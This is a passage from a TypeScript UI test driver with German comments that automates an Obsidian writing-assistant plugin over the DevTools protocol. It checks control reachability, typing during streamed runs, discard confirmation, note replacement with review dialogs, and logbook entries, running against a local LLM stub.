 *  Ein Element ohne Flaeche zaehlt als unerreichbar.
 *
 *  ⚠️ Zwei Fallen im Renderer-Ausdruck, beide hier hineingelaufen: `cdp.evaluate` schickt
 *  ihn als STRING, und er steht im Treiber in einem Template-Literal. Ein echtes Newline
 *  darin (etwa aus einem `join`) bricht drueben das String-Literal auf, ein Backtick im
 *  KOMMENTAR beendet das Template-Literal schon hier. Das erste kostet den ganzen Lauf
 *  („ABBRUCH: Renderer: Uncaught", alles danach ungemessen), das zweite faellt wenigstens
 *  im Typecheck auf. Deshalb: Zeilen als eigene Elemente, keine Backticks in Kommentaren
 *  innerhalb eines Renderer-Ausdrucks. */
async function pruefeUeberdeckung(cdp: Cdp): Promise<void> {
  const C9 = "C9 jedes Bedienelement ist erreichbar (natuerliche Hoehe)";
  const C9b = "C9b jedes Bedienelement ist erreichbar (kurzes Panel, 420 px)";
  const C9c = "C9c Gegenprobe: ohne Rollbalken wird etwas unerreichbar";
  // Bausteine aus `tools/obsidian-cdp/pflichtpunkte.ts` (Welle 23, Pilot): Fuellen mit echtem Inhalt, Ueberlauf am Panel (EIN Rollbereich),
  // Gegenprobe ohne Rollbalken. Vom Regler zaehlt nur der erste (vier gleiche Zeilen untereinander).
  const opts = {
    selektoren: BEDIENELEMENTE,
    nurErster: [".lt-dial-input", ".okit-prompt-panel-accept"],
    fuelle: { in: ".okit-stream-body" },
    ueberlauf: ".lt-panel",
    erforderlich: [".okit-prompt-panel-send", ".lt-dial-input"],
  };
  zeichnePflicht(pflichtBilanz, C9, await messeErreichbarkeit(cdp, opts));
  // Zweite Lage: ein geteilter rechter Seitenbereich (zwei gestapelte Panels) ist der Normalfall, nicht die Verrenkung. Das Leaf ueber dem
  // Panel, nicht das erste `.workspace-leaf` des Dokuments (das waere der Editor): `:has(.lt-panel)`.
  const kurz = await mitHoehe<PflichtTeilurteil>(cdp, { element: ".workspace-leaf", enthaelt: ".lt-panel", hoehe: 420 }, () => messeErreichbarkeit(cdp, opts));
  zeichnePflicht(pflichtBilanz, C9b, kurz);
  zeichnePflicht(pflichtBilanz, C9c, await gegenprobeErreichbarkeit(cdp, { selektoren: BEDIENELEMENTE, nurErster: [".lt-dial-input", ".okit-prompt-panel-accept"], rollbereich: ".lt-panel", fuelle: { in: ".okit-stream-body" } }));
}

/** Die bedingungslos zu pruefenden Bedienelemente des Panels (`.lt-freetext` gibt es nur bei der Quelle Textfeld, dafuer C9d). Seit dem Kit-Rahmen:
 *  Auftragsfeld, Senden, Kopierknopf des Rahmens unter dem Antwortbereich, die Schreibwege und Verwerfen; vom Regler zaehlt der erste. */
const BEDIENELEMENTE = [".okit-prompt-panel-input", ".okit-prompt-panel-send", ".okit-prompt-panel-copy", ".okit-prompt-panel-accept", ".okit-prompt-panel-discard", ".lt-dial-input"];

/** B11 — Fehler 1 in seinem schmaleren Fenster: der Voll-Draw am ENDE eines Laufs.
 *
 *  Die Anmerkung ist waehrend eines Streams absichtlich NICHT gesperrt; der Nutzer tippt dort
 *  die naechste Runde, waehrend er auf das Ergebnis wartet. `run()` schliesst mit einem
 *  bedingungslosen `draw()` ab, und das ersetzte bis 2026-09-08 das Feld unter dem Cursor.
 *  Einmal je Lauf statt bei jedem Tastendruck — und in dem Moment, in dem niemand hinsieht.
 *
 *  Gemessen in der B10-Form: Mutation getrennt, danach ein Fenster auf den NEGATIVEN Zustand.
 *  Die Mutation laeuft WAEHREND des Streams, gemessen wird NACH seinem Ende. Nummer nach
 *  Fehlerbild (B10s Zwilling), Ort nach Abhaengigkeit — ohne echten Lauf ist er nicht messbar.
 *  Der Rueckgabewert sagt, ob gemessen werden konnte.
 *
 *  `.lt-freetext` (Quelle „Textfeld") durchlaeuft denselben `render()`/`sourceRow()`-Codepfad
 *  wie `.okit-prompt-panel-input` (0.1.1-Nachlese, Review-Punkt: „derselbe Codepfad, kein eigener Pruefpunkt").
 *  Selektor und Anzeigename sind deshalb Parameter statt zweiter Kopie — B11b (unten) ruft
 *  dieselben zwei Funktionen mit `.lt-freetext` auf. */
async function tippeWaehrendDesLaufs(cdp: Cdp, selector = ".okit-prompt-panel-input"): Promise<boolean> {
  return (await cdp.evaluate<{ ok: boolean }>(`
    const el = document.querySelector(${q(selector)});
    if (!el) return { ok: false };
    el.focus();
    el.value = "";
    el.dispatchEvent(new Event("input", { bubbles: true }));
    document.execCommand("insertText", false, "abc");
    document.dispatchEvent(new Event("selectionchange"));
    return { ok: true };
  `)).ok;
}

async function messeB11(cdp: Cdp, selector = ".okit-prompt-panel-input", name = "B11 Tippen ueberlebt das Ende eines Laufs"): Promise<void> {
  // Die Mutation lief WAEHREND des Stroms (`tippeWaehrendDesLaufs`); hier nur das Fenster auf den negativen Zustand (Baustein `pflichtpunkte`).
  zeichnePflicht(pflichtBilanz, name, await messeFokusFenster(cdp, { selector, text: "abc" }));
  await cdp.evaluate(fokusAufraeumSkript(selector));
}

/** B11b — das Quelltextfeld (`.lt-freetext`) im Lauf. EIGENER Lauf nach C3/C4/C8/C9d: ein Quellenwechsel davor naehme C3 die
 *  Notiz-Quelle (Erster Entwurf 2026-09-17 faltete B11b in C6 und riss C3 rot). C10 raeumt die Sitzung danach ohnehin. */
async function pruefeB11bFreetext(cdp: Cdp): Promise<void> {
  // Seit dem Kit-Rahmen (Welle 37) sperrt der Rahmen im Lauf alle Felder der Station 3 (`renderControls`), das Quelltextfeld eingeschlossen; Tippen
  // waehrend des Laufs gibt es dort nicht mehr. Die Frage wird damit: ist es im Lauf gesperrt, und steht es danach frei mit unveraendertem Inhalt da
  // (der Rahmen zeichnet Station 3 am Laufende neu, der Text kommt aus `panelState.freeText`)?
  const name = "B11b Quelltextfeld ist im Lauf gesperrt (Station 3) und danach frei, mit unveraendertem Inhalt";
  const inhalt = "Quelltext fuer B11b, damit die Quelle bereit ist.";
  const klick = await waehleQuelle(cdp, 2);
  const da = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-freetext") ? { ok: true } : null;`, 3000, 200);
  if (da === null) {
    nichtGemessen(name, `Quelle „Textfeld" liess sich nicht waehlen${klick}`);
    await waehleQuelle(cdp, 1).catch(() => "");
    return;
  }
  await cdp.evaluate(`
    const ta = document.querySelector(".lt-freetext");
    ta.value = ${q(inhalt)};
    ta.dispatchEvent(new Event("input", { bubbles: true }));
    return { ok: true };
  `);
  let imLauf: boolean | null = null;
  await laufeTune(cdp, async () => {
    const w = await pollUntil<{ gesperrt: boolean }>(cdp, `
      const s = document.querySelector(".okit-prompt-panel-status");
      const ta = document.querySelector(".lt-freetext");
      return s && s.classList.contains("is-checking") && ta ? { gesperrt: ta.disabled } : null;
    `, 10_000, 100);
    imLauf = w === null ? null : w.gesperrt;
  });
  const danach = await cdp.evaluate<{ da: boolean; frei: boolean; wert: string }>(`
    const ta = document.querySelector(".lt-freetext");
    return { da: !!ta, frei: !!ta && !ta.disabled, wert: ta ? ta.value : "" };
  `);
  if (imLauf === null) nichtGemessen(name, "der Lauf stand nie mit .lt-freetext auf is-checking — die Sperre im Lauf war nicht zu sehen");
  else record(name, imLauf === true && danach.frei && danach.wert === inhalt, `im Lauf disabled=${String(imLauf)}; danach da=${danach.da}, frei=${danach.frei}, Inhalt ${danach.wert === inhalt ? "unveraendert" : `„${danach.wert.slice(0, 40)}“`}`);
  await waehleQuelle(cdp, 1).catch(() => "");
}

/** C9d — das Quell-Textfeld, und zwar wirklich gemessen.
 *
 *  C9/C9b laufen mitten in Teil C, wo die Quelle auf „Aktive Notiz" steht; `.lt-freetext`
 *  existiert dann gar nicht und wird dort nur als „nicht im Panel" protokolliert. Ausgerechnet
 *  dieses Feld war am 2026-09-07 der erste gemeldete Schaden (mit `rows="6"` angefordert, auf
 *  eine halbe Zeile eingedampft) — ein Pruefpunkt, der es nie beruehrt, deckt den Anlassfall
 *  nicht ab (Review M9).
 *
 *  Deshalb ein EIGENER kleiner Punkt am Ende von Teil C: Quelle auf „Textfeld", fuellen,
 *  Textfeld und ersten Regler messen, Quelle im `finally` zurueck. Am Ende, weil der
 *  Quellenwechsel C3/C7 die Vorbedingung naehme. */
async function pruefeTextfeldErreichbar(cdp: Cdp): Promise<void> {
  const name = "C9d Quell-Textfeld und Regler erreichbar (Quelle Textfeld)";
  let gewechselt = false;
  try {
    const klick = await waehleQuelle(cdp, 2);
    const ta = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-freetext") ? { ok: true } : null;`, 3000, 200);
    if (ta === null) { nichtGemessen(name, `Quelle „Textfeld" liess sich nicht waehlen${klick}`); return; }
    gewechselt = true;
    zeichnePflicht(pflichtBilanz, name, await messeErreichbarkeit(cdp, {
      selektoren: [".lt-freetext", ".lt-dial-input"],
      nurErster: [".lt-dial-input", ".okit-prompt-panel-accept"],
      fuelle: { in: ".okit-stream-body" },
      ueberlauf: ".lt-panel",
      erforderlich: [".lt-freetext", ".lt-dial-input"],
    }));
  } finally {
    // Die Quelle ist Zustand des Wirts, nicht des Pruefpunkts: sie geht auch dann zurueck,
    // wenn die Messung wirft.
    if (gewechselt) await waehleQuelle(cdp, 1).catch(() => "");
  }
}

/** C10 — Verwerfen (Kit-Rahmen, Station 7) fragt nach, wenn Runden existieren, und raeumt danach wirklich: keine Runde, keine Vorschau. Der Knopf bleibt
 *  stehen (fester Knopf des Rahmens), anders als das fruehere Zuruecksetzen. Bestaetigt wird der Knopf „Discard“ des Kit-Dialogs, gefunden am Text. */
async function pruefeZuruecksetzen(cdp: Cdp): Promise<void> {
  const NAME = "C10 Verwerfen fragt nach und raeumt die Runden";
  const vor = await cdp.evaluate<{ knopf: number; runden: number; vorschau: number }>(`
    return {
      knopf: document.querySelectorAll(".okit-prompt-panel-discard").length,
      runden: ${SITZUNG}.rounds.rounds.length,
      vorschau: (document.querySelector(".lt-result") || { textContent: "" }).textContent.trim().length,
    };
  `);
  if (vor.knopf !== 1 || vor.runden === 0) {
    nichtGemessen(NAME, `Vorbedingung fehlt: .okit-prompt-panel-discard=${vor.knopf}, Runden=${vor.runden} — ohne Runde gibt es keine Rueckfrage zu messen`);
    return;
  }
  await clickReal(cdp, `document.querySelector(".okit-prompt-panel-discard")`);
  const modal = await pollUntil<{ ok: boolean }>(cdp, `return [...document.querySelectorAll(".modal-button-container button")].some((b) => /^(Discard|Verwerfen)$/.test(b.textContent.trim())) ? { ok: true } : null;`, 5000, 200);
  if (modal === null) {
    record(NAME, false, `kein Bestaetigungsdialog nach dem Klick — ${vor.runden} Runden waeren ungefragt weg gewesen`);
    return;
  }
  await clickReal(cdp, `[...document.querySelectorAll(".modal-button-container button")].find((b) => /^(Discard|Verwerfen)$/.test(b.textContent.trim()))`);
  const leer = await pollUntil<{ runden: number; vorschau: number }>(cdp, `
    const n = ${SITZUNG}.rounds.rounds.length;
    if (n !== 0) return null;
    return { runden: n, vorschau: document.querySelectorAll(".lt-result").length };
  `, 5000, 250);
  record(NAME, leer !== null && leer.vorschau === 0,
    leer === null ? `Dialog bestaetigt, aber die Sitzung steht noch (${vor.runden} Runden)`
                  : `Rueckfrage kam, danach 0 Runden, .lt-result ${leer.vorschau === 0 ? "weg" : "noch da"} (vorher ${vor.runden} Runden, ${vor.vorschau} Zeichen)`);
}

/** Modell fuer Abschnitt C: Flag `--model <id>`. Ohne Flag und ohne konfiguriertes Modell misst C nichts. */
let MODELL_FLAG: string | undefined;

/** Antworten des zentralen Stubs in Abschnitt C. `lang`: genug Absaetze, dass das Panel zur Stoerzeit um mindestens 80 px
 *  ueberlaeuft (Mindestueberlauf der Folge-Messung) und danach noch Stuecke fuer Stoerung UND Wiederaufnahme kommen; `kurz`: ein Dreizeiler (die uebrigen Laeufe); `denken`: langer Denk-Text, dann das Ergebnis (C8, wird abgebrochen). */
type StubModus = "lang" | "kurz" | "denken";
const STUB_MODELL = "stub-modell";
const STUB_TAKT_MS = 200;
const STUB_LANG = Array.from({ length: 60 }, (_, i) => `${i === 0 ? "" : "\n\n"}Absatz ${i + 1}: Der Entwurf bleibt in der Sache gleich, klingt aber ruhiger und laesst dem Empfaenger mehr Raum.`);
const STUB_KURZ = ["Hallo Sam,", "\n\nkannst du mir den Bericht bis Freitag schicken?", "\n\nDanke, Jo"];
function stubAntwort(modus: StubModus): AntwortSpec {
  // Tokengross (laenge 8, kurzer Takt), nicht absatzgross: ein Push ueber die 40-px-Folge-Schwelle beendet im Kit 0.57.0 das Folgen
  // (Befund kuro-w20, Rundschreiben 3) — dann misst die Kontrolle „folgt ohne Stoerung“ die Stueckgroesse statt den Bereich.
  // `--stub-stuecke absatz` fuehrt die absatzgrossen Stuecke (B2: auf dem alten Pin rot, ab Kit 0.59.0 gruen).
  if (modus === "lang") return STUB_STUECKE === "absatz" ? { stuecke: STUB_LANG, model: STUB_MODELL } : { text: STUB_LANG.join(""), laenge: 8, takt: 20, model: STUB_MODELL };
  if (modus === "denken") return { reasoning: "Ich wäge Ton und Länge gegeneinander ab. ".repeat(40), laenge: 24, text: STUB_KURZ.join(""), model: STUB_MODELL };
  return { stuecke: STUB_KURZ, model: STUB_MODELL };
}
let stubModus: StubModus = "kurz";
/** Schaltet die Antwort des Stubs um; ohne Stub (`--model`, echter Server) ohne Wirkung. */
let stubAktiv = false;
function setzeStubModus(m: StubModus): void { if (stubAktiv) stubModus = m; }
/** `--stub-laenge kurz` fuer die Gegenprobe der Gueltigkeitsbedingung von C11b (kurze Antwort → „nichts gemessen"). */
let STUB_LAENGE: StubModus = "lang";
/** Stueckgroesse der langen Antwort: `token` (Default) oder `absatz`. */
let STUB_STUECKE: "token" | "absatz" = "token";

/** Abschnitt C. Ohne `--model` gegen den zentralen LLM-Stub (Welle 20), mit `--model <id>` gegen den echten Server auf :1234
 *  (in Welle 20 nicht gefahren: LM Studio und Ollama laufen aus). */
async function pruefeLauf(cdp: Cdp): Promise<void> {
  console.log("\nC · Lauf mit Modell");
  if (MODELL_FLAG !== undefined) { await pruefeLaufKern(cdp); return; }
  const echterEndpunkt = ENDPOINT;
  const stub = await startLlmStub({ models: [STUB_MODELL], takt: STUB_TAKT_MS, nachlaufMs: 3 * STUB_TAKT_MS, antwort: () => stubAntwort(stubModus) });
  const vorher = (await cdp.evaluate<{ eps: unknown }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints };`)).eps;
  try {
    stubAktiv = true;
    stubModus = "kurz";
    ENDPOINT = stub.url;
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: ${q(STUB_MODELL)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    console.log(`  · Abschnitt C laeuft gegen den zentralen LLM-Stub (${stub.url}, Takt ${STUB_TAKT_MS} ms), nicht gegen ${echterEndpunkt}`);
    await pruefeLaufKern(cdp);
  } finally {
    stubAktiv = false;
    ENDPOINT = echterEndpunkt;
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      if (!p) return { ok: false };
      p.settings.endpoints = ${JSON.stringify(vorher)};
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `).catch(() => null);
    await stub.stop();
  }
}

async function pruefeLaufKern(cdp: Cdp): Promise<void> {
  if (!(await endpointReachable())) {
    for (const n of C_NAMEN) nichtGemessen(n, `kein Endpunkt auf ${ENDPOINT}`);
    return;
  }
  const vorabModell = (await cdp.evaluate<{ m: string }>(`return { m: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints[0]?.model ?? "" };`)).m;
  if (vorabModell === "" && MODELL_FLAG === undefined) {
    for (const n of C_NAMEN) nichtGemessen(n, "kein Modell gewaehlt: --model <id> setzen (die Reihenfolge der Server-Liste ist kein Auswahlkriterium)");
    return;
  }
  const vorher = (await cdp.evaluate<{ t: string }>(`return { t: await app.vault.read(app.vault.getAbstractFileByPath(${q(NOTE)})) };`)).t;
  let logbuchAn = false;
  let denkenAn = false;
  let modellGeaendert = false;
  let modellVorwert = "";
  try {
    // Das Fixture ueberlaesst die Modellwahl dem Server („Server waehlt das Modell", model: "").
    // Das traegt nur, solange dort GENAU EIN Modell geladen ist. Gemessen 2026-09-07, 23:2x:
    // bei mehreren geladenen Modellen antwortet LM Studio mit 400 — auf `model: ""` mit
    // „Invalid model identifier", auf ein FEHLENDES Feld mit „Multiple models are loaded".
    // Das ist eine Eigenschaft des Endpunkts, kein Plugin-Defekt (beide Nutzlast-Formen per
    // curl gegengeprueft). Der Treiber waehlt deshalb selbst eines — aus der Liste des
    // Servers, nie hart verdrahtet: ein Modellname im Repo waere die Modell-Bibliothek eines
    // bestimmten Rechners.
    const konfiguriert = (await cdp.evaluate<{ m: string }>(`return { m: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints[0]?.model ?? "" };`)).m;
    if (konfiguriert === "") {
      const ids = await modelle();
      const gewaehlt = MODELL_FLAG;
      if (gewaehlt !== undefined && !ids.includes(gewaehlt)) throw new Error(`--model ${gewaehlt} steht nicht in der Liste des Servers (${ids.length} Modelle)`);
      if (gewaehlt !== undefined) {
        modellGeaendert = true;
        modellVorwert = konfiguriert;
        // Der Panel-Weg: `setModel` der Verbindung schreibt das Modell der aktiven Zeile, speichert und loest neu auf.
        await cdp.evaluate(`const p = app.plugins.plugins[${q(PLUGIN_ID)}]; await p.llm.setModel(${q(gewaehlt)}); return { ok: true };`);
        console.log(`  · Modell fuer diesen Lauf gesetzt: ${gewaehlt} (Einstellung war „Server waehlt", ${ids.length} Modelle geladen)`);
      }
    }
    // C6 braucht das Logbuch VOR dem ersten Lauf — es schreibt beim Abschluss eines Laufs.
    await cdp.evaluate(`
      const f = app.vault.getAbstractFileByPath(${q(LOGBOOK_FOLDER)});
      if (f) await app.vault.delete(f, true);
      return { ok: true };
    `);
    await setPluginSetting(cdp, PLUGIN_ID, "logbookEnabled", true);
    logbuchAn = true;

    // --- Lauf 1: Stream, Animation, Ausgaenge -------------------------------------
    setzeStubModus(STUB_LAENGE); // VOR dem Klick: die Antwort wird mit der Anfrage gewaehlt
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    // C5 waehrend des Streams messen: danach steht die Klasse auf is-ok und die Frage ist weg.
    const anim = await pollUntil<{ a: string; reduced: boolean }>(cdp, `
      const s = document.querySelector(".okit-prompt-panel-status");
      if (!s || !s.classList.contains("is-checking")) return null;
      const svg = document.querySelector(".okit-prompt-panel-status .okit-status-icon svg");
      if (!svg) return null;
      return { a: getComputedStyle(svg).animationName, reduced: matchMedia("(prefers-reduced-motion: reduce)").matches };
    `, 15_000, 150);
    // C5 wird waehrend des Streams gemessen und deshalb auch hier protokolliert — vor C1,
    // damit die Reihenfolge im Protokoll die Reihenfolge der Messung ist.
    if (anim === null) {
      nichtGemessen("C5 is-checking animiert", "der Zustand is-checking war in 15 s nie zusammen mit einem .okit-prompt-panel-status .okit-status-icon svg zu sehen");
    } else if (anim.reduced) {
      skipped("C5 is-checking animiert", `System steht auf prefers-reduced-motion: reduce — styles.css schaltet die Animation dort absichtlich ab (animationName=${anim.a})`);
    } else {
      record("C5 is-checking animiert", anim.a === "okit-status-spin", `animationName=${anim.a}`);
    }

    // B11: WAEHREND des Streams in die Anmerkung tippen — gemessen wird nach dem Schluss-Draw.
    const getippt = await tippeWaehrendDesLaufs(cdp);

    // C11, C11b, C11c: eine Messung, drei Teilregeln, ein Strom (`messeFolge` der Bruecke, README § Folge-Messung). Seit dem Kit-Rahmen (Welle 37) rollt der Rumpf
    // des Antwortbereichs selbst (`.okit-prompt-panel-stream`, hoechstens 16em), nicht mehr das Panel (`.lt-panel` lief nie ueber: 0 von 3 Staenden); gemessen wird
    // dort, wie in 3d-codeblocks (`PP_STREAM_BODY`). Nach dem Erfolg leert sich der Antwortbereich und die Vorschau steht darunter: das misst C1. Der Strom laeuft,
    // solange `.okit-prompt-panel-status` auf is-checking steht; die Werte (Ueberlauf >= 80, >= 3 Staende, 24 px, 4 px Toleranz) sind die der Bruecke.
    const folge = await messeFolge(cdp, {
      selector: ".lt-panel .okit-prompt-panel-stream .okit-stream-body",
      laeuft: () => hasClass(cdp, ".okit-prompt-panel-status", "is-checking"),
      wiederaufnahme: true,
    });
    zeichneFolge({ record, unmeasured: nichtGemessen }, {
      kontrolle: "C11 Panel folgt dem Strom",
      folge: "C11b Hochscrollen im Strom wird respektiert",
      wiederaufnahme: "C11c Zurueck am Ende folgt das Panel wieder",
    }, folge);
    setzeStubModus("kurz");
    const done = await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && (s.classList.contains("is-ok") || s.classList.contains("is-error")) ? { ok: true } : null;`, 120_000, 500);
    if (getippt) await messeB11(cdp);
    else nichtGemessen("B11 Tippen ueberlebt das Ende eines Laufs", "keine .okit-prompt-panel-input im Panel — ohne Eingabefeld ist der Punkt gegenstandslos");
    const ok = done !== null && (await hasClass(cdp, ".okit-prompt-panel-status", "is-ok"));
    const preview = (await text(cdp, ".lt-result")) ?? "";
    record("C1 Stream liefert Ergebnis", ok && preview.length > 0, ok ? `${preview.length} Zeichen, Anfang: „${preview.slice(0, 80).replace(/\s+/g, " ")}“` : `Status: ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}`);

    if (!ok) {
      for (const n of C_AUSGAENGE) nichtGemessen(n, "Lauf 1 lieferte kein Ergebnis — die Ausgaenge sind ohne eines gegenstandslos");
      return;
    }
    record("C2 Kopieren freigegeben", (await disabled(cdp, ".okit-prompt-panel-copy")) === false, `disabled=${await disabled(cdp, ".okit-prompt-panel-copy")}`);

    // C9 hier, nicht spaeter: ein Ergebnis steht, die Ausgangsknoepfe sind frei, und C3/C4
    // veraendern danach Quelle und aktiven Tab.
    await pruefeUeberdeckung(cdp);

    // --- C7 VOR C3/C4: „Notiz ersetzen“ lehnt ab, wenn der Body seit dem Lauf ein anderer ist (`noteReplacement`). Seit dem Kit-Rahmen ist der Knopf
    // dabei nicht gesperrt (der Rahmen fragt beim Klick); gemessen wird, dass nichts geschrieben wird und die Statuszeile den Grund nennt.
    const C7 = "C7 Notiz ersetzen lehnt ab, wenn der Body seit dem Lauf geaendert wurde, und nennt den Grund";
    const wegNotiz = await cdp.evaluate<{ da: boolean; frei: boolean }>(`const b = ${weg("Replace note")}; return { da: !!b, frei: !!b && !b.disabled };`);
    if (!wegNotiz.frei) {
      nichtGemessen(C7, `Vorbedingung fehlt: Knopf „Replace note“ da=${wegNotiz.da}, frei=${wegNotiz.frei}`);
    } else {
      await cdp.evaluate(`
        const leaf = app.workspace.getMostRecentLeaf(app.workspace.rootSplit);
        const ed = leaf.view.editor;
        ed.replaceRange("X", { line: ed.lastLine(), ch: ed.getLine(ed.lastLine()).length });
        return { ok: true };
      `);
      const mitX = (await cdp.evaluate<{ t: string }>(`return { t: app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue() };`)).t;
      await clickReal(cdp, `${weg("Replace note")}`);
      const abgelehnt = await pollUntil<{ t: string }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && s.classList.contains("is-error") ? { t: s.textContent } : null;`, 5000, 250);
      const nachher = (await cdp.evaluate<{ t: string }>(`return { t: app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue() };`)).t;
      record(C7, abgelehnt !== null && /changed since|geändert/i.test(abgelehnt.t) && nachher === mitX,
        abgelehnt === null ? `keine Ablehnung in der Statuszeile („${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}“), Notiz ${nachher === mitX ? "unveraendert" : "UEBERSCHRIEBEN"}`
                           : `Statuszeile „${abgelehnt.t.trim().slice(0, 120)}“, Notiz ${nachher === mitX ? "unveraendert" : "UEBERSCHRIEBEN"}`);
      await cdp.evaluate(`
        const ed = app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor;
        const l = ed.lastLine(); const ch = ed.getLine(l).length;
        if (ed.getLine(l).endsWith("X")) ed.replaceRange("", { line: l, ch: ch - 1 }, { line: l, ch });
        return { ok: true };
      `);
    }

    // --- C6: zweiter Lauf, danach traegt das Logbuch zwei Eintraege ---------------
    const ok2 = await laufeTune(cdp);
    const logbuch = await pollUntil<{ text: string; path: string }>(cdp, `
      const f = app.vault.getMarkdownFiles().find((x) => x.path.startsWith(${q(`${LOGBOOK_FOLDER}/LingoTuner `)}));
      if (!f) return null;
      const t = await app.vault.read(f);
      return (t.match(/^## /gm) || []).length >= 2 ? { text: t, path: f.path } : null;
    `, 15_000, 500);
    if (!ok2) {
      nichtGemessen("C6 Logbuch anlegen und anhaengen", `der zweite Lauf lieferte kein Ergebnis (Status: ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}) — ohne zwei fertige Laeufe ist der Punkt nicht messbar`);
    } else {
      const kopf = logbuch !== null && logbuch.text.startsWith("---\ntype: lingotuner-log\n---\n");
      const n = logbuch === null ? 0 : (logbuch.text.match(/^## /gm) ?? []).length;
      record("C6 Logbuch anlegen und anhaengen", logbuch !== null && kopf, logbuch === null ? `keine Datei ${LOGBOOK_FOLDER}/LingoTuner YYYY-MM.md mit zwei Eintraegen` : `${logbuch.path}: Frontmatter type: lingotuner-log, ${n} Eintraege`);
    }

    // --- C3/C4: die schreibenden Ausgaenge. Ersetzen fragt zuerst („Review changes“, Einstellung `changeReview`, Vorgabe `before-write`), vor dem Schreiben liegt ein Schnappschuss. Gegenfall zuerst: Abbrechen. ---
    const C3 = "C3 Notiz ersetzen fragt mit „Review changes“: Abbrechen schreibt nichts, Alles uebernehmen ersetzt den Body, Frontmatter bleibt, Schnappschuss liegt im Plugin-Ordner";
    const schnappschuesse = `
      const wurzel = app.vault.configDir + "/plugins/${PLUGIN_ID}/snapshots";
      const sammle = async (d) => { if (!(await app.vault.adapter.exists(d))) return []; const l = await app.vault.adapter.list(d); let out = [...l.files]; for (const f of l.folders) out = out.concat(await sammle(f)); return out; };
      return { dateien: await sammle(wurzel) };`;
    // Gemessen wird der NEUE Stand, nicht die Zahl: die Staffelung des Kits haelt je Datei hoechstens sechs Staende „heute“ und raeumt beim Schreiben
    // den aeltesten weg; nach mehreren Laeufen am selben Tag blieb die Zahl gleich (7 → 7, Nachlauf Welle 37), obwohl ein Stand entstanden war (CORE-TEST-21).
    const snapVor = (await cdp.evaluate<{ dateien: string[] }>(schnappschuesse)).dateien;
    const stand = (await cdp.evaluate<{ t: string }>(`return { t: await app.vault.read(app.vault.getAbstractFileByPath(${q(NOTE)})) };`)).t;
    const ausgabe = (await aktiveAusgabe(cdp)) ?? "";
    const liesEditor = async (): Promise<string> => (await cdp.evaluate<{ t: string }>(`return { t: app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue() };`)).t;
    const vorEditor = await liesEditor();
    // Gegenfall: Abbrechen schreibt nichts, auch keinen Schnappschuss.
    await clickReal(cdp, `${weg("Replace note")}`);
    const abbruch = await bedienePruefdialog(cdp, "cancel");
    await new Promise((r) => setTimeout(r, 500));
    const nachAbbruch = await liesEditor();
    const dateiNachAbbruch = (await cdp.evaluate<{ t: string }>(`return { t: await app.vault.read(app.vault.getAbstractFileByPath(${q(NOTE)})) };`)).t;
    const snapAbbruch = (await cdp.evaluate<{ dateien: string[] }>(schnappschuesse)).dateien.filter((f) => !snapVor.includes(f));
    const abbruchOk = abbruch.ok && nachAbbruch === vorEditor && dateiNachAbbruch === stand && snapAbbruch.length === 0;
    await schliesseOffeneDialoge(cdp);
    // Uebernehmen.
    await clickReal(cdp, `${weg("Replace note")}`);
    const uebernahme = await bedienePruefdialog(cdp, "apply");
    const changed = await pollUntil<{ t: string }>(cdp, `const t = app.workspace.getMostRecentLeaf(app.workspace.rootSplit).view.editor.getValue(); return t !== ${q(vorEditor)} ? { t } : null;`, 10_000, 250);
    const snapNach = (await cdp.evaluate<{ dateien: string[] }>(schnappschuesse)).dateien;
    const snapNeu = snapNach.filter((f) => !snapVor.includes(f));
    const bodyOk = changed !== null && ausgabe !== "" && changed.t.includes(ausgabe);
    const frontOk = changed !== null && changed.t.startsWith("---\ntype: draft\n---");
    record(C3, abbruchOk && uebernahme.ok && bodyOk && frontOk && snapNeu.length === 1,
      `Abbrechen: ${abbruch.ist}, Notiz ${nachAbbruch === vorEditor && dateiNachAbbruch === stand ? "unveraendert" : "VERAENDERT"}, neue Schnappschuesse ${snapAbbruch.length} · Uebernehmen: ${uebernahme.ist}, `
      + (changed === null ? `Notiz unveraendert, Statuszeile „${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}“` : `Body ${bodyOk ? "= Ausgabe" : "NICHT die Ausgabe"}, Frontmatter ${frontOk ? "steht" : "WEG"}`)
      + `, Schnappschuesse ${snapVor.length} → ${snapNach.length}, neu: ${snapNeu.length === 0 ? "keiner" : snapNeu.map((f) => f.split("/").slice(-2).join("/")).join(", ")}`);
    await schliesseOffeneDialoge(cdp);

    await pruefeNeueNotiz(cdp);
    await pruefeMarkierungErsetzen(cdp);

    // --- C8: der Lauf wird abgebrochen und hinterlaesst eine Teilrunde -----------
    denkenAn = true;
    await pruefeGedanken(cdp);

    // --- C9d vor C10: er wechselt die Quelle und braucht ein Panel mit Inhalt ---
    await pruefeTextfeldErreichbar(cdp);

    // --- B11b nach C3/C4/C8/C9d, vor C10: eigener dritter Lauf mit Quelle "Textfeld" — ab
    // hier haengt nichts Nachfolgendes mehr an einer zur Notiz passenden Session-Runde.
    await pruefeB11bFreetext(cdp);

    // --- C10 ganz zuletzt: er raeumt die Sitzung, alles danach saehe eine leere ---
    await pruefeZuruecksetzen(cdp);
  } finally {
    // Der Lauf hinterlaesst nichts im Vault: Notiz zurueck, Logbuch weg, Einstellung zurueck.
